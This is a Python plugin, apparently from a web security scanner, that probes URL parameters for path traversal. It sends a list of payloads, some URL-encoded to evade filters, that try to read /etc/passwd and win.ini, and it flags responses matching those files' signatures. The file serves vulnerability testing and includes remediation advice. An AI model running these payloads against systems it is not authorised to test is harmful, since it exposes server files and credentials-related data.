"""
P4 - Path Traversal / Directory Traversal.
Category: A01:2025 Broken Access Control.

Injects traversal sequences into URL query parameters and checks responses
for file content signatures:
  - Unix: root:x:0:0: (etc/passwd format)
  - Windows: [extensions] or [fonts] (win.ini format)

Payloads include URL-encoded variants to bypass naive filters that strip
plain "../" sequences.
"""
from __future__ import annotations

import re

import httpx

from core import AttackPlugin, Context, Finding, Severity, Target, register

TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "../../../Windows/win.ini",
    "..%5c..%5c..%5cWindows%5cwin.ini",
]

FILE_PARAMS = [
    "file", "path", "filename", "page", "doc",
    "read", "load", "include", "template", "view",
]

_UNIX_SIG = re.compile(r"root:[x*]:0:0:", re.I)
_WIN_SIG = re.compile(r"\[extensions\]|\[fonts\]", re.I)
_GENERIC_SIG = re.compile(r"bin/bash|bin/sh|nobody:|daemon:", re.I)


@register
class PathTraversalPlugin(AttackPlugin):
    name = "path_traversal"
    owasp_category = "A01:2025 Broken Access Control"

    async def run(self, target: Target, ctx: Context) -> list[Finding]:
        base = target.base_url
        findings: list[Finding] = []

        # Probe the base URL plus common file-serving paths.
        candidates = [base]
        for suffix in ("/static/", "/files/", "/download", "/image", "/read"):
            candidates.append(base.rstrip("/") + suffix)

        async with httpx.AsyncClient(timeout=ctx.timeout, follow_redirects=False) as client:
            for url in candidates[:3]:
                for payload in TRAVERSAL_PAYLOADS:
                    for param in FILE_PARAMS:
                        try:
                            r = await client.get(url, params={param: payload})
                        except httpx.HTTPError:
                            continue

                        body = r.text
                        hit = None
                        if _UNIX_SIG.search(body):
                            hit = "/etc/passwd exposed (Unix)"
                        elif _WIN_SIG.search(body):
                            hit = "win.ini exposed (Windows)"
                        elif _GENERIC_SIG.search(body):
                            hit = "Unix system file content in response"

                        if hit:
                            findings.append(Finding(
                                category=self.owasp_category,
                                title=f"Path Traversal: {hit}",
                                severity=Severity.CRITICAL,
                                cvss_vector="CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N",
                                cvss_score=8.7,
                                evidence=(f"Payload '{payload}' on {url}?{param}= "
                                          f"returned HTTP {r.status_code} with file content: "
                                          f"{body[:300]}"),
                                recommendation=("Validate and sanitize all file paths server-side. "
                                                "Use an allow-list of permitted files/directories. "
                                                "Never pass user input directly to file system APIs."),
                                target=url, plugin=self.name,
                                request=f"GET {url}?{param}={payload}",
                                response=f"HTTP {r.status_code} - file content detected",
                            ))
                            break
                    if findings:
                        break
                if findings:
                    break

        if not findings:
            findings.append(Finding(
                category=self.owasp_category,
                title="Path Traversal: no vulnerable parameter found",
                severity=Severity.INFO,
                evidence=(f"Tested {len(TRAVERSAL_PAYLOADS)} payloads x {len(FILE_PARAMS)} parameters "
                          f"on {min(3, len(candidates))} URL(s). No file content in responses."),
                recommendation="Keep sanitizing file paths and avoid exposing file-serving endpoints.",
                target=base, plugin=self.name,
            ))
        return findings
